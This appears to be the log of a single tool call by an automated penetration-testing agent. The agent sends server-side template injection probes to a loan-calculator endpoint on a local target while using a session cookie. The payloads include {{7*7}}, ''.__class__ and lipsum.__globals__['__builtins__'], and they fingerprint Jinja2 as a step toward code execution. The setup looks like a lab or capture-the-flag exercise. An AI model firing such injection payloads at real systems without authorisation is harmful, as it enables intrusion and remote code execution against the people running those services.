# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若响应无差异改用 packet 模式或触发 500 报错栈","directly_call_identifier":"ssti_engine_fingerprint_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32890","concurrent":4,"delay-seconds":0,"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.atZ0Ow.5F6h7p9N-FTxPFTJH-hjqoggkBo","https":"auto","max-body-size":4096,"method":"GET","paths":"/total_loan_payments?principal=%7B%25raw%25%7D%7B%7B7%2A7%7D%7D%7B%25endraw%25%7D\u0026payment=100\u0026term=60\n/total_loan_payments?principal=%7B%25%20if%201%3D%3D1%20%25%7Da%7B%25%20endif%20%25%7D\u0026payment=100\u0026term=60\n/total_loan_payments?principal=%7B%7B%20%27%27.__class__%20%7D%7D\u0026payment=100\u0026term=60\n/total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27__builtins__%27%5D%20%7D%7D\u0026payment=100\u0026term=60","redirect-times":0,"timeout":10},"next_movements":[{"content":"在 /total_loan_payments principal 参数测试 {% raw %}、{% if %} 与 __class__ 访问链，确认 Jinja2 引擎指纹","id":"engine_fingerprint_test","op":"add"}]}
```

